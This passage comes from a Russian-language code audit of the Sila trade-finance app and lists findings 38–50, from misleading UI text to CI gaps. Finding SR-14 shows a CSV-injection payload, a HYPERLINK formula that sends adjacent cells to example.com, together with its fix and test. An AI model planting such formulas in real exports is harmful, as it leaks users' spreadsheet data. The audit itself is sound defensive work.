- **Готово, когда:** `repro/FD/bank-seats.test.ts` тест «the issuing bank the goods are consigned to reads its role…»: до исправления падает, после проходит
- **Основание:** UCP 600 ст. 2 (issuing bank), публикация ICC 600; практика отгрузки «to order of the issuing bank».
- **Внесено:** `e9570028` (23.11.2026, «Arabic out of the interface: Russian and English only») — строка с `holdingBank`
- **Поправка проверяющего (обязательна):** «Кем внесено»: 63f140df. При 63f140df bankRoleWords уже первой проверял holdingBank(s) === org и возвращался; e9570028 только заменил арабский текст русским.
- **Размер:** S

## `web/src/lib/sila/finance-ui.ts` · `detailsSub`

### 38. FD-12 (низкая): Подзаголовок реквизитов Sila в «Финансах» говорит «Из них собираются счёт на оплату, счёт-фактура на аванс и УПД», а составляется только счёт на оплату

- **Открывает снова:** В-41
- **Где:** Администратор Sila → «Финансы» → «Реквизиты Sila»
- **Что не так:** На сервере есть только `GET /api/billing/invoices/:id/pdf` (счёт на оплату, `server/src/routes/api.ts:613`); `GET /api/admin/billing` (`ops.ts:82`) отдаёт пополнения со сроком счёта-фактуры (`invoiceDue`) и платы по месяцам с НДС, но ни счёт-фактура, ни УПД не составляются (`git grep -i "упд\|счет-фактур" server/src` — только комментарий `ops.ts:80`). Подзаголовок `finance-ui.ts:25` говорит, что они «собираются».
- **Правило:** `web/src/lib/sila/finance-ui.ts:25 detailsSub` (одна фраза, обещающая не сделанное).
- **Код (все места):** `web/src/lib/sila/finance-ui.ts:25`, `server/src/routes/ops.ts:82`, `server/src/routes/api.ts:613`
- **Функции:** detailsSub
- **Те же файлы правят:** SR-03, SR-02, SR-06, SR-16
- **Исправление:** `finance-ui.ts detailsSub` — заменить текст (и в каталоге сообщений) на сказанное выше; либо составить PDF счёта-фактуры на аванс и УПД (этап 2 В-41) и оставить фразу.
- **Страж:** Не нужен.
- **Воспроизведение:** Чтение `server/src/routes/api.ts:613`, `server/src/routes/ops.ts:76–95`, `web/src/lib/sila/finance-ui.ts:25`; поиск по `server/src`.
- **Готово, когда:** `GET /api/admin/billing` отдаёт PDF счёта-фактуры на аванс по каждому пополнению и УПД за месяц, либо фраза в «Финансах» не обещает их
- **Основание:** НК РФ ст. 168 п. 3 — по записи решения (`ops.ts:80`); у источника (pravo.gov.ru) мной не проверено. Решение В-41 и принятые экраны фазы D.
- **Внесено:** `c49032ca` (08.12.2026, «Финансы: the fee switched on by Sila's administrator, Sila's details for its invoices, the importer's balance, Excel in the upload window»)
- **Размер:** S; ждёт: этап 2 решения В-41 (счёт-фактура на аванс и УПД) или правка текста

## `web/src/lib/sila/finance.ts` · `journalCsv`

### 39. SR-14 (низкая): Ведомость CSV из «Финансов» пишет название компании как есть, и Excel выполняет его как формулу

- **Где:** Sila (администратор) → «Финансы» → «Ведомость за месяц» (CSV)
- **Что не так:** `repro/SR/journal-csv.ts`: компания `=HYPERLINK("https://example.com/?"&A2&B2;"Открыть")` → строка `2026-12-10,"=HYPERLINK(""https://example.com/?""&A2&B2;""Открыть"")",+7700000000,…,-1+2`. Excel считает ячейку, которая начинается с `=`, `+`, `-` или `@`, формулой, и кавычки CSV этого не меняют.
- **Правило:** `web/src/lib/sila/finance.ts:145 journalCsv`, функция `cell` экранирует только кавычки и запятые
- **Код (все места):** `web/src/lib/sila/finance.ts:145`, `web/src/app/admin/finances/page.tsx:49`
- **Функции:** journalCsv
- **Те же файлы правят:** PS-09
- **Исправление:** `finance.ts:145` `cell`: `if (/^[=+\-@\t\r]/.test(t)) t = "'" + t;` перед кавычками.
- **Страж:** В тесте факта `journalCsv` (`server/test/finance.test.ts`): для всех столбцов текстовая ячейка, начинающаяся с `=+-@`, выходит с апострофом
- **Воспроизведение:** `cd server && npx tsx ../docs/build/audit/2026-12-14/repro/SR/journal-csv.ts`
- **Готово, когда:** `repro/SR/journal-csv.ts` печатает `"'=HYPERLINK(…"` и `'-1+2`
- **Основание:** OWASP, «CSV Injection» (owasp.org/www-community/attacks/CSV_Injection)
- **Внесено:** `c49032ca`, 08.12.2026, «Финансы: the fee switched on by Sila's administrator, Sila's details for its invoices, the importer's balance, Excel in the upload window»
- **Размер:** S

## `server/src/core/execute.ts` · `parseArgs`

### 40. SR-19 (низкая): Правило ядра разрешает контакту по ссылке `inviteOrg`, `addMember`, `setDigest`, `joined`, `markRead`, `closeCompany`, а сервер отказывает `not_from_a_link`

- **Где:** сторона по ссылке (S-09, S-10, S-11, S-39, S-41) → сервер
- **Что не так:** `seat-commands.csv`: 29 строк NO, все у ссылок. Пример: S-39 `inviteOrg` — `on_screen allowed`, сервер `403 not_from_a_link`. Страница ссылки (`web/src/app/request`) этих кнопок не показывает, поэтому человек расхождения не видит.
- **Правило:** `server/src/core/execute.ts:67 parseArgs` (`caller.kind === "link" && !spec.link`) — правило живёт вне `policy.ts`; `web/src/lib/sila/policy.ts` (`isTeamAdmin`, `namesCompany`) не знает, что вызывающий — ссылка
- **Код (все места):** `server/src/core/execute.ts:67`, `server/src/core/registry.ts`, `web/src/lib/sila/policy.ts`
- **Функции:** parseArgs
- **Те же файлы правят:** FD-05, FD-04, SR-05, RL-07, FD-10
- **Исправление:** `web/src/lib/sila/policy.ts`: `export const LINK_COMMANDS`; `server/src/core/registry.ts` берёт `link: LINK_COMMANDS.has(name)`; в `COMMANDS` (`actions.ts:9244`) отказ `not_from_a_link`, если у `Actor` признак ссылки
- **Страж:** `server/test/registry.test.ts`: для каждой команды `spec.link === LINK_COMMANDS.has(name)`
- **Воспроизведение:** `repro/SR/grid.ts`, `seat-commands.csv` (строки с `agree=NO`)
- **Готово, когда:** `grid.ts S-09 S-39`: 0 строк NO
- **Основание:** CLAUDE.md, «One function per fact»
- **Внесено:** `63f140df`, 18.11.2026
- **Размер:** M

## `docs/adr/0021-party-due-diligence.md`

### 41. SR-13 (низкая): Проверяющий Sila может думать, что публикации о контрагенте проверены, а такой проверки нет

- **Где:** сервер: не на экране (проверка контрагента, ADR 0021)
- **Что не так:** В `server/.env.example:146-148` есть `GDELT_DOC=…`, `render.yaml` говорит «Wikidata, GLEIF, GDELT and RDAP». Ни одна строка `server/src` не читает `GDELT_DOC` и не обращается к GDELT (`grep -ri gdelt server/src` пуст). Ключ `media` есть только в типах и подписях (`web/src/lib/sila/diligence.ts:26,70`, `server/src/core/registry.ts:506`).
- **Правило:** `server/src/diligence/diligence.ts` (нет функции `mediaCheck`); `docs/adr/0021-party-due-diligence.md:17,39`
- **Код (все места):** `docs/adr/0021-party-due-diligence.md:39`, `server/src/diligence/diligence.ts`
- **Исправление:** Убрать `GDELT_DOC` из `.env.example:148`, GDELT из комментариев `render.yaml` и `.env.example:139`; в ADR 0021 отметить «not built».
- **Страж:** `server/test/zz-audit/A6-09.test.ts` расширить на `server/.env.example`: каждая настройка в нём читается кодом
- **Воспроизведение:** `grep -rni gdelt server/src web/src/lib`
- **Готово, когда:** Расширенный A6-09 проходит; ADR не обещает проверки
- **Основание:** ADR 0021
- **Внесено:** `63f140df`, 18.11.2026
- **Размер:** S

## `docs/adr/0013-reference-data-and-screening.md`

### 42. SR-18 (низкая): Решение называет действующим `REGISTRY_WATCH`, которого нет в коде

- **Открывает снова:** A6-09
- **Где:** `docs/adr/0013-reference-data-and-screening.md:25-30`
- **Что не так:** ADR 0013 «Registry watch (5 Oct 2026)… (`REGISTRY_WATCH`, `REGISTRY_WATCH_EVERY_HOURS`)… `registryChanged`» остался без пометки. `registryChanged` в коде тоже нет.
- **Правило:** ADR не обновлён в `c5cb5ed6`
- **Код (все места):** `docs/adr/0013-reference-data-and-screening.md:25`
- **Исправление:** `docs/adr/0013-reference-data-and-screening.md:25`: пометка о замене
- **Страж:** Не нужен
- **Воспроизведение:** `grep -rn REGISTRY_WATCH server/src infra` пуст
- **Готово, когда:** ADR помечен
- **Основание:** `drizzle/0045_registry_watch_dropped.sql`
- **Внесено:** `c5cb5ed6`, 08.12.2026 (удаление без правки ADR)
- **Размер:** S

## `web/src/components/live.tsx` · `useLinkState`

### 43. PS-08 (низкая): Человек открывает ссылку из письма без её хвоста и видит «Загрузка…» или «Подождите…» — через 15 секунд и навсегда

- **Где:** `/request/`, `/request/bank-set/`, `/request/bl/`, `/accept/`, `/verify-email/`, `/join/` без `?t=` или `?token=`
- **Что не так:** `useLinkState` при пустом коде выходит до запроса (`if (!LIVE || !token) return;`), поэтому `ready` и `failed` остаются ложными, и страница вечно показывает `<Loading />`. Так же `/accept` (`if (!token || …) return;`), `/verify-email` (`if (… (!token && !change)) return;`) и `/join` (`if (!key || …) return;`). Через 15 секунд текст тот же (`run/wait.cjs`).
- **Правило:** `web/src/components/live.tsx:51 useLinkState` (строка 58), читают `party-screen.tsx:136`, `app/request/bank-set/page.tsx:43`, `bl-screen.tsx:85`; `app/accept/page.tsx:30`; `app/verify-email/page.tsx:35`; `app/join/page.tsx:33`.
- **Код (все места):** `web/src/components/live.tsx:51`, `web/src/app/accept/page.tsx:30`, `web/src/app/verify-email/page.tsx:35`, `web/src/app/join/page.tsx:33`
- **Функции:** useLinkState
- **Исправление:** `live.tsx:58`: при пустом коде `setFailed("not_found")`. В `accept`, `verify-email`, `join`: при пустом коде задать `problem` тем же сообщением, что для 410/404.
- **Страж:** Не нужен отдельный: `repro/PS/PS-stand.cjs` (шаг PS-08) в живой набор `public.cjs` — каждая страница ссылки без кода через 5 с не показывает «Загрузка…/Подождите…».
- **Воспроизведение:** `repro/PS/PS-stand.cjs` (6 × FAIL PS-08); `run/wait.cjs` ru и en
- **Готово, когда:** `repro/PS/PS-stand.cjs`: было 6 × «FAIL PS-08 … Загрузка…», станет 6 × PASS
- **Основание:** Правило аудита: «pages that don't wait for ever», «failures said» (AUDIT-PROMPT-2, агент 3)
- **Внесено:** `63f140df`, 18.11.2026, «Sila v2026.11.18 for the Russian adaptation»
- **Размер:** S

## `web/src/app/admin/finances/page.tsx`

### 44. PS-09 (низкая): Сотрудник Sila без прав администратора открывает /admin/finances из закладки или ссылки и видит пустую область без объяснения

- **Где:** участник оператора → `/admin/finances/`; любой сотрудник импортера при выключенном сборе → `/trade/balance/`
- **Что не так:** `if (!me || !canManageFinances(...)) return null;` и `if (!me || !canSeeBalance(...)) return null;`: основная область пуста, ни отказа, ни ссылки назад.
- **Правило:** `web/src/app/admin/finances/page.tsx:34`; `web/src/app/trade/balance/page.tsx:29`. Касается каждого, кому правило отказывает.
- **Код (все места):** `web/src/app/admin/finances/page.tsx:34`, `web/src/app/trade/balance/page.tsx:29`
- **Те же файлы правят:** FD-11, SR-14
- **Исправление:** Вместо `return null` — `<Empty>` с сообщением каталога, как «Поставка не найдена» на `trade/bl/page.tsx:21`.
- **Страж:** Не нужен: шаг PS-09 в `repro/PS/PS-stand.cjs`.
- **Воспроизведение:** `repro/PS/PS-stand.cjs` (FAIL PS-09: main пуст); обход opmember и importer/impmember
- **Готово, когда:** `repro/PS/PS-stand.cjs`: было «FAIL PS-09 … main says ""», станет PASS с текстом отказа
- **Основание:** Правило аудита «failures said»; CLAUDE.md «A screen leads with where things stand»
- **Внесено:** `c49032ca`, 08.12.2026, «Финансы: the fee switched on by Sila's administrator, Sila's details for its invoices, the importer's balance…»
- **Размер:** S

## `server/src/core/fixtures.ts`

### 45. PS-12 (низкая): Ольга Смирнова из Роспотребнадзора видит на своей русской странице «Olga Smirnova»

- **Где:** любое демо-место → `/account/` на русском (имя рядом с адресом)
- **Что не так:** `fixtures.ts:66` создаёт учётную запись с `name: st.people[...].name.en`, хотя у людей демо есть русское имя. Песочница (sila-ru) показывает именно демо.
- **Правило:** `server/src/core/fixtures.ts:66`. Касается всех людей демо с входом.
- **Код (все места):** `server/src/core/fixtures.ts:66`
- **Исправление:** `fixtures.ts:66`: `name: ruOf(st.people[ids[0]].name)`.
- **Страж:** Не нужен: шаг PS-12 в `repro/PS/PS-stand.cjs`.
- **Воспроизведение:** `repro/PS/PS-stand.cjs` (FAIL PS-12); обход: «Olga Smirnova» и другие латинские имена на русских страницах `/account/`
- **Готово, когда:** `repro/PS/PS-stand.cjs`: было «FAIL PS-12 … Olga Smirnova», станет PASS
- **Основание:** CLAUDE.md «the country's own language first»
- **Внесено:** `63f140df`, 18.11.2026, «Sila v2026.11.18 for the Russian adaptation»
- **Поправка проверяющего (обязательна):** Место: только стенды разработки и тестов. Утверждение «песочница sila-ru показывает именно демо» неверно: при NODE_ENV=production демо отказано (fixtures.ts:42) и учётные записи демо тоже (fixtures.ts:61), а образ и render.yaml ставят production. Серьёзность низкая остаётся.
- **Размер:** S

## `server/test/catalogue.ts` · `catalogueProblems`

### 46. PS-11 (низкая): Русский текст уведомлений, первый язык продукта, ни один тест не сверяет со спецификацией

- **Где:** `server/test/spec/messages.json`, `server/test/catalogue.ts`, `scripts/messages/merge.mjs`, `docs/build/MESSAGES.md`
- **Что не так:** Русский есть только у 34 из 649 строк. `catalogueProblems` ищет строку по английской форме (`ROWS.get(en)`) и сверяет адресата и вид письма, русский не сравнивает. `merge.mjs:17` не добавляет `ru` к существующим строкам. В `MESSAGES.md` русский столбец пуст.
- **Правило:** `server/test/catalogue.ts:67 catalogueProblems` (поиск строки 79); `scripts/messages/merge.mjs:17`. Касается всех 649 уведомлений.
- **Код (все места):** `server/test/catalogue.ts:67`, `scripts/messages/merge.mjs:17`
- **Функции:** catalogueProblems
- **Исправление:** `merge.mjs:17`: дописывать `r.ru` и в существующие строки; `catalogue.ts:79`: после поиска строки `if (r.ru && title.ru && shape(st, title.ru, s) !== r.ru) out.push(…)`. Один раз перезаписать спецификацию из записей прогонов.
- **Страж:** `repro/PS/PS-11.test.ts` (у каждой строки есть ru) и сверка ru в `catalogueProblems`.
- **Воспроизведение:** `repro/PS/PS-11.test.ts` (красный: 615 без ru); чтение `catalogue.ts`, `merge.mjs`
- **Готово, когда:** `repro/PS/PS-11.test.ts`: было `withoutRussian: 615`, станет 0
- **Основание:** CLAUDE.md «One sentence per meaning … in every language the product speaks»; «the country's own language first»
- **Внесено:** `63f140df`, 18.11.2026, «Sila v2026.11.18 for the Russian adaptation»
- **Размер:** M

## `server/scripts/coverage-floor.mjs` · `FILES`

### 47. SR-12 (низкая): `finance.ts`, `road.ts`, `summary-spec.ts`, `ending.ts`, `mode-words.ts` и ещё 166 файлов `web/src/lib/sila` не входят в порог покрытия

- **Где:** система выпуска (`server/scripts/coverage-floor.mjs`)
- **Что не так:** `coverage-floor.mjs:16` `FILES` — 12 файлов: actions, plan, policy, bank, procedure, agency, view, engine, parties, credit, originals, review. Строка «all» суммирует только их. Файлы, добавленные после 18.11, не меряются, в том числе правила платы (`finance.ts`, 157 строк) и автоперевозки (`road.ts`, 102).
- **Правило:** `server/scripts/coverage-floor.mjs:16` (ручной список файлов)
- **Код (все места):** `server/scripts/coverage-floor.mjs:16`
- **Функции:** FILES
- **Исправление:** `coverage-floor.mjs:16`: `FILES` = все ключи `coverage-final.json` под `/lib/sila/`, кроме списка исключений с причиной. Файл без строки в `coverage-floor.json` даёт отказ «no floor».
- **Страж:** Сама проверка после исправления
- **Воспроизведение:** Чтение `coverage-floor.mjs`; `ls web/src/lib/sila/*.ts` = 183
- **Готово, когда:** `node scripts/coverage-floor.mjs /tmp/cov` печатает строку для `finance.ts` и `road.ts`
- **Основание:** `docs/build/COVERAGE.md:1-4`
- **Внесено:** `63f140df`, 18.11.2026
- **Размер:** S

## `scripts/check.sh`

### 48. SR-11 (низкая): Дорожка «none» говорит «nothing a test reaches changed (docs, screens, brand)», хотя экраны проверяют живые наборы

- **Где:** система выпуска (`scripts/check.sh`)
- **Что не так:** Разбор падений (журналы прогонов): **12** — ядро `packs-broker` (дорожка core поймала бы); walks 2, 3 — сообщения вне каталога в обходах full (только `--full`); живые наборы: everyone-air, CSP на странице мониторинга администратора, цепочка открытого проверяющего, ebl (никогда). **13** — `walk-commands addRule` (только `--db`); покрытие `policy.ts` 96,7 % < 96,9 % (только `--full`); everyone-air timeout (никогда). **14** — `walk-commands addRule` (только `--db`). **16** — walks 3, `journeys-turns-1` (только `--full`); живые наборы features, documents, road-meat: «Sila's sign-in is Keycloak's page», формулировка проформы, ветеринарная партия (никогда). Изменения в `web/src/app`, `server/scripts`, `infra/keycloak`, `.github` попадают в `lane=none` (`check.sh:28`) и не запускают ничего, даже сборку.
- **Правило:** `scripts/check.sh:23-28` (выбор дорожки) и `:62` (текст дорожки none)
- **Код (все места):** `scripts/check.sh:28`, `scripts/check.sh:62`
- **Исправление:** `check.sh:28`: дорожка `web` для `^web/src/app/|^web/src/components/` (`npm run build` в web, `check-reads`). Дорожка `realm` для `^infra/keycloak/` (`node -e` разбор realm, сравнение `passwordPolicy`). `:62`: текст «docs, brand».
- **Страж:** Не нужен
- **Воспроизведение:** Журналы прогонов 12, 13, 14, 16 (`gh api …/jobs/<id>/logs`); чтение `check.sh`
- **Готово, когда:** Изменение одной строки в `web/src/app/page.tsx` → `check.sh` пишет «lane: web» и запускает сборку
- **Основание:** CLAUDE.md, Working rules («Test what the change touches»)
- **Внесено:** `f507aa59`, 29.11.2026, «One test per fact, one gate for the reader, and only the lane a change touches»
- **Размер:** M

## `server/test/walk-commands.test.ts`

### 49. SR-10 (низкая): Основной набор идёт в `walks` (по частям), в `coverage` целиком и ещё раз внутри `walk-commands` в задании `server`

- **Где:** система выпуска (`ci.yml`)
- **Что не так:** Прогон 12 (`766090f7`): одна ошибка ядра `packs-broker.test.ts` уронила `server` (через `walk-commands`), `coverage` и `walks 4`. `server/test/walk-commands.test.ts:41` запускает `scripts/test.mjs core` целиком. `coverage` (`ci.yml:112`) запускает его снова. Есть путь дешевле, но он нигде не описан. `deploy.mjs` берёт последний запуск каждого задания на коммите (`deploy.mjs:53-55`), так что «Re-run failed jobs» на том же коммите засчитывается. Для нестабильных живых наборов (прогон 13: everyone-air timeout) это безопасно, потому что коммит тот же.
- **Правило:** `server/test/walk-commands.test.ts:41` (вложенный прогон ядра); `.github/workflows/ci.yml:112` (покрытие как третий прогон ядра)
- **Код (все места):** `server/test/walk-commands.test.ts:41`, `.github/workflows/ci.yml:112`, `scripts/deploy.mjs:53`
- **Те же файлы правят:** SR-04
- **Исправление:** `coverage` запускать с `SILA_RECORD` и отдавать запись `walk-commands` через артефакт, а в `walk-commands.test.ts:41` читать запись, не запуская ядро. В README раздел «Если прогон упал».
- **Страж:** Не нужен
- **Воспроизведение:** Журналы заданий прогонов 12, 13, 14, 16 (`ci/*.log` в черновике SR); чтение `walk-commands.test.ts`, `ci.yml`, `deploy.mjs`
- **Готово, когда:** В журнале прогона выпуска строка «core» встречается один раз на часть и ни разу в `server`
- **Основание:** CLAUDE.md («never run every suite»); задание аудита 4.6
- **Внесено:** `63f140df`, 18.11.2026
- **Размер:** M

## `(без кода: тексты и настройки)`

### 50. FD-13 (низкая): `README.md` говорит «3,000 ₽ per shipment checked, 12,000 ₽ per declaration» и «there is no billing module yet», хотя действует одна плата при открытии досье по ступеням и модуль «Финансы» есть

- **Открывает снова:** В-41
- **Где:** `README.md`, часть 15 «Fees»
- **Что не так:** `README.md:164` «the plan's fees, paid by the importer in roubles: 3,000 ₽ per shipment checked, 12,000 ₽ per declaration»; `README.md:165` «there is no billing module yet».
- **Правило:** `README.md:163–165` (часть 15) не обновлена с решением В-41 и коммитом `c49032ca`.
- **Код:** нет строки кода (текст, настройка или процесс)
- **Исправление:** Переписать `README.md` часть 15 по решению В-41 (этап 4 плана В-41).
- **Страж:** Не нужен.
- **Воспроизведение:** Чтение `README.md:163–165` при `7b759c04`; `actions.ts:1176–1219`, `finance.ts`.
- **Готово, когда:** `README.md` часть 15 называет действующую плату и модуль «Финансы»
- **Основание:** Решение владельца В-41.
- **Внесено:** строка 164: с начала истории клона (`63f140df`); строка 165: `fc6ff460` (24.11.2026, «Russia only: the last … traces out (заголовок сокращён: он называет прежний рынок), the guard over the whole repository»); не обновлены в `c49032ca`
- **Поправка проверяющего (обязательна):** Остаётся; в него влит SR-15 (те же строки README 164–165).
- **Размер:** S; ждёт: этап 4 решения В-41
